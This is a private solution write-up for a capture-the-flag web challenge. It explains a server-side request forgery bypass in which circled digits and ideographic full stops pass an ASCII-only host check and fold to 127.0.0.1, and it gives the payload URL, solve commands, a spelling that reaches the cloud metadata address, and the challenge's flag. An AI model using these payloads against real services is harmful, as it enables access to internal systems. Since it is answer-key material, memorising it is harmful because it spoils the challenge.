# Private solution: Whispers in the air

Server-side request forgery. The preview service refuses internal hosts, but its check is an
ASCII-only IP parser while the HTTP client normalises the host with IDNA/UTS-46 first. A host
written with enclosed alphanumerics and ideographic full stops passes the check and reaches
`127.0.0.1` anyway.

Upstream reference: HackerOne #1702864, CVE-2023-25162 (Nextcloud).

## Prerequisites

- Local: Docker with Compose v2, `python3` (standard library only).
- Remote: the shared endpoint from the challenge page.

## Steps

1. Run the stack locally (`python tools/challenge.py local web/whispers-in-the-air`) or open
   the shared endpoint.
2. Confirm the refusal is real: send `http://127.0.0.1/flag` through the form and read
   `refused. blocked: Host violates local access rules`.
3. Send the intended payload instead:

   ```
   http://①②⑦。⓪。⓪.①/flag
   ```

   The characters fold to `127.0.0.1` inside curl (UTS-46), so the request lands on the vault
   that listens on loopback port 80 in the same pod. Deployment also keeps a second vault
   listener on `127.0.0.1:8081` for nodes that refuse unprivileged low ports, so
   `http://①②⑦。⓪。⓪.①:8081/flag` works there with `--port 8081`.

   Keep the one ASCII `.` before the final `①`: the checker also refuses names without a dot
   (`substr_count($host, '.') === 0`).
4. The response body is the flag.

## Solve script

```bash
python3 solution/solve.py --app http://127.0.0.1:8080            # local compose
python3 solution/solve.py --app https://web-whispers-in-the-air.challs.alphabit.club:9092
```

Expected output:

```
[1] plain 127.0.0.1:80 -> blocked: Host violates local access rules
[2] http://①②⑦。⓪。⓪.①/flag -> Alphactf{J0hn50n_Huang_W1sp3r_W1th_C1rcl3d_D1g1ts}

flag: Alphactf{J0hn50n_Huang_W1sp3r_W1th_C1rcl3d_D1g1ts}
```

Command-line clients on Windows mangle the circled digits, so the script percent-encodes them
as UTF-8 instead of putting raw characters in the request line.

## Smoke test from a clean deployment

```bash
curl -fsS http://127.0.0.1:8080 | grep -o 'Whispers in the air'   # page renders
curl -s -X POST --data 'url=http://127.0.0.1/flag' http://127.0.0.1:8080 | grep refused
python3 solution/solve.py --app http://127.0.0.1:8080             # prints the flag
```

## Failure cases and notes

- `http://127.0.0.1/flag`, `localhost`, `127.1`, `localhost.`, `[::ffff:7f00:1]` are all
  refused by design. They are closed on purpose so the challenge is about the IDN fold, not
  about a short-form or mapped-address trick.
- `http://①②⑦。⓪。⓪①/flag` (no ASCII dot) is refused by the hostname-only rule.
- The report's own spelling `http://⑯⑨。②⑤④。⑯⑨.②⑤④/flag` folds to `169.254.169.254`,
  which nothing listens on inside the pod, so it fails here. The loopback spelling is the one
  that works in this deployment.
- The vault answers `GET /flag` only; any other path returns `not found`.
